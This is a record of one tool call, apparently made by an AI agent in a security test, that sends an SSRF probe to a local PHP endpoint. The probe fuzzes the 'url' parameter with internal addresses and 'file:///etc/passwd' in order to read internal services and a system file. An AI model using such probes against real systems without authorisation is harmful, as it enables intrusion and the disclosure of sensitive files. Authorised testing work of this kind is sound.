# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"url":"{{params(u)}}"},"fuzztag":true,"max-requests":3,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"u":["http://127.0.0.1:4455/","http://127.0.0.1:8081/index.php","file:///etc/passwd"]}},"identifier":"sku_url_ssrf_probe"}
```

